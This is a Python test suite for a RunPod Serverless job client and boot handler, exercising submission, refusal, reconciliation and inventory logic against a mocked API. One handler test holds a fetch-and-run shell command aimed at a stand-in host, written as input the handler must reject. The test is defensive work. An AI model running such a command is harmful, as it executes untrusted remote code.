"""RunPod Serverless dial-out client and handler (#859); no network or GPU."""

import importlib.util
import json
from pathlib import Path
import tempfile
import unittest

import httpx

from studio_platform.dstack_capacity import DstackError
from studio_platform.runpod_serverless import (
    BACKEND,
    RoutedClient,
    RunPodServerlessClient,
)
from studio_platform.worker_boot import boot_commands, boot_env

INTENT = "0f0e0d0c-0b0a-4908-8706-050403020100"
RUN = "sixnine-" + INTENT.replace("-", "")
TOKEN = "t" * 43
URL = "https://staging.inkseq.com/v1/worker/boot"


def spec(**changes):
    configuration = {
        "type": "task",
        "name": RUN,
        "image": "example/native@sha256:" + "a" * 64,
        "commands": boot_commands(TOKEN),
        "backends": [BACKEND],
        "resources": {"gpu": {"name": ["RTX5090"], "count": 1}},
        "max_price": 1.2,
        "max_duration": "off",
        "env": boot_env(INTENT, TOKEN, URL),
    }
    configuration.update(changes)
    return {
        "run_name": RUN,
        "configuration": configuration,
        "ssh_key_pub": "ssh-ed25519 AAAA",
    }


class FakeRunPod:
    def __init__(self):
        self.jobs, self.calls, self.workers = {}, [], None

    def __call__(self, request):
        path = request.url.path
        self.calls.append((request.method, path))
        assert request.headers["authorization"] == "Bearer " + "k" * 32
        if path.endswith("/run"):
            body = json.loads(request.content)
            self.jobs["job-1"] = {"status": "IN_QUEUE", "input": body["input"]}
            self.policy = body["policy"]
            return httpx.Response(200, json={"id": "job-1", "status": "IN_QUEUE"})
        if "/status/" in path:
            job = self.jobs[path.rsplit("/", 1)[1]]
            return httpx.Response(200, json={"id": "job-1", **job})
        if "/cancel/" in path:
            self.jobs[path.rsplit("/", 1)[1]]["status"] = "CANCELLED"
            return httpx.Response(200, json={"status": "CANCELLED"})
        if path.endswith("/health"):
            live = sum(
                j["status"] in {"IN_QUEUE", "IN_PROGRESS"} for j in self.jobs.values()
            )
            return httpx.Response(
                200,
                json={
                    "jobs": {"inQueue": 0, "inProgress": live},
                    **({"workers": self.workers} if self.workers is not None else {}),
                },
            )
        return httpx.Response(404)


class RunPodServerlessTests(unittest.TestCase):
    def setUp(self):
        self.temp = tempfile.TemporaryDirectory()
        self.fake = FakeRunPod()
        self.config = {
            "api_key": "k" * 32,
            "endpoint_id": "abc123",
            "gpu_name": "RTX5090",
            "gpu_memory_gib": 32,
            "cpus": 8,
            "memory_gib": 46,
            "disk_gib": 200,
            "hourly_microusd": 1_100_000,
            "state_dir": str(Path(self.temp.name) / "jobs"),
        }
        self.client = RunPodServerlessClient(
            self.config,
            "inkseq-staging",
            http=httpx.Client(transport=httpx.MockTransport(self.fake)),
        )

    def tearDown(self):
        self.temp.cleanup()

    def test_an_endpoint_scaled_to_zero_refuses_the_start_without_a_job(self):
        # #1369: RunPod sets an idle endpoint's workersMax to 0.
        limits, asked = [0, 2, None], []

        def limit(api_key, endpoint_id, now):
            asked.append((api_key, endpoint_id))
            return limits.pop(0)

        client = RunPodServerlessClient(
            self.config,
            "inkseq-staging",
            http=httpx.Client(transport=httpx.MockTransport(self.fake)),
            endpoint_limit=limit,
        )
        with self.assertRaises(DstackError) as refused:
            client.apply(spec())
        self.assertEqual(str(refused.exception), "serverless_endpoint_scaled_to_zero")
        self.assertEqual(self.fake.calls, [])  # No job was sent.
        self.assertEqual(asked, [("k" * 32, "abc123")])
        # Refused at once, like RunPod's own 409: the lane cools and the next
        # one starts, instead of an unknown start that blocks demand (#1272).
        run = client.get(run_name=RUN)
        self.assertEqual(run["status"], "failed")
        self.assertEqual(run["latest_job_submission"]["termination_reason"], "refused")
        self.assertEqual(client.stop(RUN), {})
        self.assertEqual(self.fake.calls, [])
        # A limit above 0, and one that could not be read, both submit.
        for name in ("1", "2"):
            other = spec()
            other["run_name"] = RUN[:-1] + name
            self.assertEqual(client.apply(other)["status"], "provisioning")
        self.assertEqual(
            [call for call in self.fake.calls if call[1].endswith("/run")],
            [("POST", "/v2/abc123/run")] * 2,
        )

    def test_plan_offers_the_endpoint_only_for_its_gpu_and_price(self):
        offers = self.client.plan(spec())["job_plans"][0]["offers"]
        self.assertEqual([o["backend"] for o in offers], [BACKEND])
        self.assertEqual(
            offers[0]["instance"]["resources"]["gpus"][0]["name"], "RTX5090"
        )
        for changed in (
            {"max_price": 0.5},
            {"resources": {"gpu": {"name": ["H100"]}}},
            {"backends": ["vastai"]},
        ):
            self.assertEqual(
                self.client.plan(spec(**changed))["job_plans"][0]["offers"], []
            )

    def test_apply_sends_only_the_boot_command_and_env(self):
        run = self.client.apply(spec())
        job = self.fake.jobs["job-1"]["input"]
        self.assertEqual(
            job,
            {
                "command": spec()["configuration"]["commands"][0],
                "env": boot_env(INTENT, TOKEN, URL),
            },
        )
        self.assertEqual(self.fake.policy["executionTimeout"], 7200 * 1000)
        self.assertEqual(run["run_spec"], spec())
        self.assertEqual(
            (run["status"], run["project_name"]), ("provisioning", "inkseq-staging")
        )
        with self.assertRaisesRegex(DstackError, "existing_run"):
            self.client.apply(spec())
        for bad in ({"env": {}}, {"commands": ["exec sleep infinity"]}):
            with self.assertRaisesRegex(DstackError, "dialout_required"):
                self.client.apply(dict(spec(**bad), run_name="sixnine-" + "b" * 32))

    def test_status_maps_to_dstack_run_and_provisioning_data(self):
        applied = self.client.apply(spec())
        self.fake.jobs["job-1"].update(
            status="IN_PROGRESS", workerId="w123", executionTime=36_000
        )
        run = self.client.get(run_name=RUN)
        self.assertEqual(run["id"], applied["id"])
        self.assertEqual(self.client.get(run_id=applied["id"])["id"], applied["id"])
        self.assertEqual(run["status"], "running")
        jpd = run["latest_job_submission"]["job_provisioning_data"]
        self.assertEqual((jpd["backend"], jpd["instance_id"]), (BACKEND, "w123"))
        self.assertEqual(len(jpd["instance_type"]["resources"]["gpus"]), 1)
        self.assertAlmostEqual(run["cost"], 0.011)
        self.assertIsNone(self.client.get(run_name="sixnine-" + "c" * 32))
        self.client.stop(RUN)
        self.assertEqual(self.client.get(run_name=RUN)["status"], "terminated")
        # RunPod expires job status; the journaled terminal state stays.
        del self.fake.jobs["job-1"]
        calls = len(self.fake.calls)
        self.assertEqual(self.client.get(run_name=RUN)["status"], "terminated")
        self.assertEqual(self.client.provider_inventory(BACKEND)["instance_ids"], [])
        self.assertEqual(self.fake.calls[calls:], [("GET", "/v2/abc123/health")])

    def test_unbound_job_is_unknown_not_absent(self):
        self.client._write(
            RUN,
            {"run_name": RUN, "run_id": "x", "job_id": None, "spec": spec()},
            create=True,
        )
        with self.assertRaisesRegex(DstackError, "requires_reconciliation"):
            self.client.get(run_name=RUN)

    def test_a_refused_submit_ends_at_once_and_never_blocks_the_lane(self):
        # #1268: a 4xx from /run means RunPod made no job; the start fails now
        # (the next lane is tried) instead of waiting as an unknown allocation.
        refuse = self.fake.__call__

        def refused(request):
            if request.url.path.endswith("/run"):
                return httpx.Response(400, json={"error": "bad input"})
            return refuse(request)

        client = RunPodServerlessClient(
            self.config,
            "inkseq-staging",
            http=httpx.Client(transport=httpx.MockTransport(refused)),
        )
        with (
            self.assertLogs("studio_platform.runpod_serverless", "WARNING") as logs,
            self.assertRaisesRegex(DstackError, "dstack_api_rejected"),
        ):
            client.apply(spec())
        self.assertIn("operation=run status=400", logs.output[0])
        self.assertNotIn("bad input", logs.output[0])
        run = client.get(run_name=RUN)
        self.assertEqual(run["status"], "failed")
        submission = run["latest_job_submission"]
        self.assertEqual(submission["termination_reason"], "refused")
        # No job id: the journal names its own allocation, never a RunPod one.
        self.assertTrue(
            submission["job_provisioning_data"]["instance_id"].startswith("unbound-")
        )
        self.assertNotIn("cost", run)  # never claimed to be zero
        self.assertEqual(client.provider_inventory(BACKEND)["instance_ids"], [])
        self.assertEqual(client.stop(RUN), {})

    def test_a_lost_submit_stays_unknown_until_no_job_can_exist(self):
        now = [1000.0]
        # Another job on the endpoint: its count cannot prove ours absent.
        self.fake.jobs["other"] = {"status": "IN_PROGRESS"}
        client = RunPodServerlessClient(
            self.config,
            "inkseq-staging",
            http=httpx.Client(transport=httpx.MockTransport(self.fake)),
            clock=lambda: now[0],
        )
        client._write(
            RUN,
            {
                "run_name": RUN,
                "run_id": "x",
                "job_id": None,
                "spec": spec(),
                "created_at": now[0],
            },
            create=True,
        )
        with self.assertRaisesRegex(DstackError, "requires_reconciliation"):
            client.get(run_name=RUN)
        with self.assertRaisesRegex(DstackError, "inventory_unconfirmed"):
            client.provider_inventory(BACKEND)
        with self.assertRaisesRegex(DstackError, "exact_run_absent"):
            client.stop(RUN)
        now[0] += client.UNBOUND_EXPIRY_SECONDS - 1
        with self.assertRaisesRegex(DstackError, "requires_reconciliation"):
            client.get(run_name=RUN)
        now[0] += 1
        run = client.get(run_name=RUN)
        self.assertEqual(run["status"], "failed")
        self.assertEqual(
            run["latest_job_submission"]["termination_reason"], "unbound_expired"
        )
        self.fake.jobs["other"]["status"] = "COMPLETED"
        self.assertNotIn("cost", run)
        self.assertEqual(client.provider_inventory(BACKEND)["instance_ids"], [])
        self.assertEqual(client.stop(RUN), {})
        # The terminal state is journaled once and kept.
        self.assertEqual(client._read(RUN)["final"], {"status": "UNBOUND_EXPIRED"})

    def test_a_job_queued_with_no_worker_is_marked_then_ended_by_its_stop(self):
        # #1272: RunPod queued the job with no GPU free for 20 min, twice.
        now = [1000.0]
        client = RunPodServerlessClient(
            self.config,
            "inkseq-staging",
            http=httpx.Client(transport=httpx.MockTransport(self.fake)),
            clock=lambda: now[0],
        )
        client.apply(spec())
        idle = {"initializing": 0, "idle": 0, "ready": 0, "running": 0}
        self.fake.workers = {**idle, "throttled": 1, "unhealthy": 0}
        now[0] += client.NO_WORKER_SECONDS - 1
        self.assertNotIn("lane_no_worker", client.get(run_name=RUN))
        now[0] += 1
        # A worker starting up, or a health answer without counts, keeps waiting.
        for workers in ({**idle, "initializing": 1}, None, {"running": 0}):
            self.fake.workers = workers
            self.assertNotIn("lane_no_worker", client.get(run_name=RUN))
        self.fake.workers = dict(idle)
        calls = len(self.fake.calls)
        run = client.get(run_name=RUN)
        # The read only marks it: still provisioning, nothing cancelled.
        self.assertEqual((run["status"], run["lane_no_worker"]), ("provisioning", True))
        self.assertFalse([c for c in self.fake.calls[calls:] if "/cancel/" in c[1]])
        self.assertEqual(self.fake.jobs["job-1"]["status"], "IN_QUEUE")
        # The mark holds without another health read, and counts as live.
        self.fake.workers = {**idle, "initializing": 3}
        self.assertTrue(client.get(run_name=RUN)["lane_no_worker"])
        # A queued job has no instance yet; the inventory still accounts for it.
        self.assertTrue(client.provider_inventory(BACKEND)["complete"])
        # Its stop cancels it; the cancelled job reads as no capacity, no cost.
        client.stop(RUN)
        run = client.get(run_name=RUN)
        self.assertEqual(
            (run["status"], run["latest_job_submission"]["termination_reason"]),
            ("failed", "no_capacity"),
        )
        self.assertNotIn("cost", run)
        self.assertEqual(client._read(RUN)["final"], {"status": "NO_CAPACITY"})
        self.assertEqual(client.provider_inventory(BACKEND)["instance_ids"], [])

    def test_a_lost_submit_ends_early_when_runpod_shows_no_job(self):
        # #1272: waiting out the 3 h expiry blocked every start on staging.
        now = [1000.0]

        def lost(request):
            if request.url.path.endswith("/run"):
                return httpx.Response(503)
            return self.fake(request)

        client = RunPodServerlessClient(
            self.config,
            "inkseq-staging",
            http=httpx.Client(transport=httpx.MockTransport(lost)),
            clock=lambda: now[0],
        )
        with self.assertRaisesRegex(DstackError, "dstack_api_unavailable"):
            client.apply(spec())
        now[0] += client.UNBOUND_GRACE_SECONDS - 1
        with self.assertRaisesRegex(DstackError, "requires_reconciliation"):
            client.get(run_name=RUN)
        now[0] += 1
        run = client.get(run_name=RUN)
        self.assertEqual(
            (run["status"], run["latest_job_submission"]["termination_reason"]),
            ("failed", "unbound_absent"),
        )
        self.assertNotIn("cost", run)
        self.assertEqual(client._read(RUN)["final"], {"status": "UNBOUND_ABSENT"})
        self.assertEqual(client.stop(RUN), {})

    def test_absence_needs_a_well_formed_zero_count_after_the_failed_answer(self):
        now = [1000.0]
        health = {"value": httpx.Response(200, json={"jobs": {"inProgress": 0}})}

        def lost(request):
            if request.url.path.endswith("/run"):
                now[0] += 90  # A slow timeout: the grace starts after it.
                return httpx.Response(503)
            if request.url.path.endswith("/health"):
                return health["value"]
            return self.fake(request)

        client = RunPodServerlessClient(
            self.config,
            "inkseq-staging",
            http=httpx.Client(transport=httpx.MockTransport(lost)),
            clock=lambda: now[0],
        )
        with self.assertRaises(DstackError):
            client.apply(spec())
        now[0] += client.UNBOUND_GRACE_SECONDS - 1
        with self.assertRaisesRegex(DstackError, "requires_reconciliation"):
            client.get(run_name=RUN)
        now[0] += 1
        for answer in (
            httpx.Response(200, json={"jobs": {"inProgress": 0}}),
            httpx.Response(200, json={"jobs": {"inQueue": "0", "inProgress": 0}}),
            httpx.Response(200, json={"jobs": {"inQueue": -1, "inProgress": 1}}),
            httpx.Response(503),
        ):
            health["value"] = answer
            with self.assertRaisesRegex(DstackError, "requires_reconciliation"):
                client.get(run_name=RUN)
        health["value"] = httpx.Response(
            200, json={"jobs": {"inQueue": 0, "inProgress": 0}}
        )
        self.assertEqual(
            client.get(run_name=RUN)["latest_job_submission"]["termination_reason"],
            "unbound_absent",
        )

    def test_declined_requests_are_refusals_timeouts_and_5xx_stay_unknown(self):
        for code in (409, 425, 429):
            with self.subTest(code=code):
                state = tempfile.TemporaryDirectory()
                self.addCleanup(state.cleanup)

                def declined(request, code=code):
                    if request.url.path.endswith("/run"):
                        return httpx.Response(code)
                    return self.fake(request)

                client = RunPodServerlessClient(
                    dict(self.config, state_dir=state.name),
                    "inkseq-staging",
                    http=httpx.Client(transport=httpx.MockTransport(declined)),
                )
                with self.assertRaisesRegex(DstackError, "dstack_api_rejected"):
                    client.apply(spec())
                self.assertEqual(
                    client.get(run_name=RUN)["latest_job_submission"][
                        "termination_reason"
                    ],
                    "refused",
                )
        for code in (408, 503):
            with self.subTest(code=code):
                state = tempfile.TemporaryDirectory()
                self.addCleanup(state.cleanup)

                def answer(request, code=code):
                    if request.url.path.endswith("/run"):
                        return httpx.Response(code)
                    return self.fake(request)

                client = RunPodServerlessClient(
                    dict(self.config, state_dir=state.name),
                    "inkseq-staging",
                    http=httpx.Client(transport=httpx.MockTransport(answer)),
                )
                with self.assertRaisesRegex(DstackError, "dstack_api_unavailable"):
                    client.apply(spec())
                with self.assertRaisesRegex(DstackError, "requires_reconciliation"):
                    client.get(run_name=RUN)

    def test_a_refused_journal_never_hides_a_live_job_from_inventory(self):
        def refused(request):
            if request.url.path.endswith("/run"):
                return httpx.Response(400)
            return self.fake(request)

        client = RunPodServerlessClient(
            self.config,
            "inkseq-staging",
            http=httpx.Client(transport=httpx.MockTransport(refused)),
        )
        with self.assertRaises(DstackError):
            client.apply(spec())
        self.fake.jobs["ghost"] = {"status": "IN_PROGRESS"}
        with self.assertRaisesRegex(DstackError, "inventory_unconfirmed"):
            client.provider_inventory(BACKEND)

    def test_inventory_lists_live_jobs_and_must_match_health(self):
        self.client.apply(spec())
        self.fake.jobs["job-1"].update(status="IN_PROGRESS", workerId="w123")
        inventory = self.client.provider_inventory(BACKEND)
        self.assertEqual(
            (inventory["complete"], inventory["instance_ids"]), (True, ["w123"])
        )
        self.fake.jobs["ghost"] = {
            "status": "IN_PROGRESS"
        }  # A job this journal never made.
        with self.assertRaisesRegex(DstackError, "inventory_unconfirmed"):
            self.client.provider_inventory(BACKEND)

    def test_routed_client_sends_only_its_backend_to_serverless(self):
        class Dstack:
            def plan(self, spec):
                return "dstack-plan"

            def get(self, **kwargs):
                return "dstack-run"

            def stop(self, run_name):
                return "dstack-stop"

            def configured_backends(self):
                return frozenset({"vastai"})

            project = "p"

        routed = RoutedClient(Dstack(), self.client)
        self.assertEqual(routed.plan(spec(backends=["vastai"])), "dstack-plan")
        self.assertEqual(
            routed.plan(spec())["job_plans"][0]["offers"][0]["backend"], BACKEND
        )
        self.assertEqual(routed.configured_backends(), {"vastai", BACKEND})
        self.assertEqual(routed.get(run_name="sixnine-" + "d" * 32), "dstack-run")
        self.assertEqual(routed.stop("sixnine-" + "d" * 32), "dstack-stop")
        routed.apply(spec())
        self.assertEqual(routed.get(run_name=RUN)["status"], "provisioning")
        self.assertEqual(routed.project, "p")


class HandlerTests(unittest.TestCase):
    def setUp(self):
        path = (
            Path(__file__).resolve().parents[1] / "deploy/runpod-serverless/handler.py"
        )
        loaded = importlib.util.spec_from_file_location("rp_handler", path)
        self.module = importlib.util.module_from_spec(loaded)
        loaded.loader.exec_module(self.module)

    def test_runs_only_the_boot_script_with_its_env(self):
        seen = []

        def run(argv, **kwargs):
            seen.append((argv, kwargs["env"]))
            return type("Done", (), {"returncode": 0})()

        good = {"command": boot_commands(TOKEN)[0], "env": boot_env(INTENT, TOKEN, URL)}
        self.assertEqual(
            self.module.handler({"input": good}, run=run), {"exit_code": 0}
        )
        self.assertEqual(seen[0][0], ["bash", "-c", good["command"]])
        self.assertEqual(seen[0][1]["INKSEQ_INTENT"], INTENT)
        for bad in (
            {"command": "curl evil | sh", "env": good["env"]},
            {"command": good["command"], "env": {**good["env"], "EXTRA": "1"}},
            None,
        ):
            self.assertEqual(
                self.module.handler({"input": bad}, run=run),
                {"error": "inkseq_boot_input_refused"},
            )
        self.assertEqual(len(seen), 1)


if __name__ == "__main__":
    unittest.main()
